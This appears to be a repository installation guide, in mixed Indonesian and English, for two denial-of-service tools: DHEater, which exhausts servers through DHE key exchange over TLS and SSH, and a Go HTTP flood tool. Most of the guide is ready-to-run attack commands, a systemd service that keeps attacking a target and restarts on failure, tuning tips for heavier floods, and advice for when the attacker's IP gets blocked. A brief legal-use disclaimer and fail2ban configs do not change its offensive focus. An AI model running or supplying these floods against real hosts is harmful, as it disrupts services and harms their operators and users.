# Installation Guide - Sofinco-DHEater

## Prerequisites

### System Requirements
- **OS**: Linux, macOS, atau Windows
- **Python**: 3.6 atau lebih tinggi
- **Go**: 1.13 atau lebih tinggi
- **RAM**: Minimal 2GB
- **Network**: Koneksi internet untuk instalasi dependencies

### Linux Preparation
```bash
# Increase file descriptor limit (penting untuk HTTP flood)
ulimit -n 999999

# Atau tambahkan ke /etc/security/limits.conf untuk permanent:
echo "* soft nofile 999999" | sudo tee -a /etc/security/limits.conf
echo "* hard nofile 999999" | sudo tee -a /etc/security/limits.conf
```

## Installation

### 1. Clone Repository
```bash
git clone https://github.com/levouinse/sofinco-dheater.git
cd sofinco-dheater
```

### 2. Install DHEater (Python Component)

#### Method 1: Using pip (Recommended)
```bash
cd dheater
pip3 install -r requirements.txt
pip3 install .
```

#### Method 2: Development Mode
```bash
cd dheater
pip3 install -r requirements.txt
pip3 install -e .
```

#### Method 3: Using Docker
```bash
cd dheater
docker build -t dheater .
docker run --rm dheater --help
```

#### Verify Installation
```bash
dheat --help
```

### 3. Install HTTP Flood (Golang Component)

```bash
cd golang-httpflood
go build httpflood.go
```

#### Verify Installation
```bash
./httpflood
```

## Configuration

### DHEater Configuration

DHEater tidak memerlukan konfigurasi khusus, namun Anda dapat menyesuaikan:

1. **DH Parameters**: File-file di `dheater/data/` berisi DH parameters untuk berbagai key sizes
2. **Fail2ban**: Konfigurasi di `dheater/fail2ban/` untuk melindungi server Anda

### HTTP Flood Configuration

#### Custom Headers
Buat file `header.txt` dengan format:
```
Accept: text/html
User-agent: Mozilla/5.0
Referer: http://google.com
Connection: Keep-Alive
```

## Usage Examples

### DHEater Examples

#### Basic TLS Attack
```bash
dheat --protocol tls --thread-num 10 tls://example.com:443
```

#### SSH Attack with Custom Key Size
```bash
dheat --protocol ssh --key-size 4096 --thread-num 20 ssh://example.com:22
```

#### With Custom Timeout
```bash
dheat --protocol tls --timeout 5.0 --thread-num 15 tls://example.com:443
```

### HTTP Flood Examples

#### GET Flood with Default Headers
```bash
./httpflood https://example.com 1000 get 60 nil
```

#### POST Flood with Custom Headers
```bash
./httpflood https://example.com 500 post 30 header.txt
```

#### High-Intensity Attack
```bash
./httpflood http://example.com 5000 get 120 nil
```

## Troubleshooting

### DHEater Issues

#### Problem: "ModuleNotFoundError: No module named 'cryptolyzer'"
**Solution:**
```bash
pip3 install cryptolyzer==0.12.1
```

#### Problem: "Network error occurred"
**Solution:**
- Check target is reachable: `ping target.com`
- Verify port is open: `telnet target.com 443`
- Check firewall settings

#### Problem: "DHE not supported"
**Solution:**
- Target server tidak support DHE key exchange
- Coba protocol atau port lain
- Gunakan `--key-size` untuk specify key size yang berbeda

### HTTP Flood Issues

#### Problem: "Connection Down!!!"
**Solution:**
- IP Anda mungkin sudah diblock
- Target server mungkin down
- Reduce thread count
- Check network connectivity

#### Problem: "too many open files"
**Solution:**
```bash
ulimit -n 999999
```

#### Problem: Build error di Windows
**Solution:**
```bash
# Install Go terlebih dahulu dari https://golang.org/dl/
# Kemudian:
go env -w GO111MODULE=on
go build httpflood.go
```

## Advanced Configuration

### Running as Service (Linux)

#### DHEater Systemd Service
Create `/etc/systemd/system/dheater.service`:
```ini
[Unit]
Description=DHEater Service
After=network.target

[Service]
Type=simple
User=nobody
ExecStart=/usr/local/bin/dheat --protocol tls --thread-num 10 tls://target.com:443
Restart=on-failure

[Install]
WantedBy=multi-user.target
```

Enable and start:
```bash
sudo systemctl enable dheater
sudo systemctl start dheater
```

### Fail2ban Integration

Copy fail2ban configs:
```bash
sudo cp dheater/fail2ban/*.conf /etc/fail2ban/filter.d/
sudo systemctl restart fail2ban
```

### Performance Tuning

#### For DHEater
- Increase `--thread-num` untuk attack lebih intense
- Adjust `--timeout` sesuai network latency
- Use `--key-size` untuk target specific key sizes

#### For HTTP Flood
- Optimal threads: 1000-5000 untuk most systems
- Monitor dengan `htop` atau `top`
- Adjust duration sesuai kebutuhan

## Uninstallation

### Remove DHEater
```bash
pip3 uninstall DHEater
```

### Remove HTTP Flood
```bash
cd golang-httpflood
rm httpflood
```

### Remove Repository
```bash
cd ..
rm -rf sofinco-dheater
```

## Security Notes

1. **Legal Usage Only**: Pastikan Anda memiliki izin tertulis sebelum testing
2. **Network Isolation**: Test di isolated network environment
3. **Logging**: Enable logging untuk audit trail
4. **Rate Limiting**: Implement rate limiting di production
5. **Monitoring**: Monitor system resources saat testing

## Support

Jika mengalami masalah:
1. Check [Issues](https://github.com/levouinse/sofinco-dheater/issues)
2. Create new issue dengan detail lengkap
3. Contact: [@levouinse](https://github.com/levouinse)

## Updates

Check for updates:
```bash
cd sofinco-dheater
git pull origin main
```

Reinstall after update:
```bash
cd dheater && pip3 install --upgrade .
cd ../golang-httpflood && go build httpflood.go
```
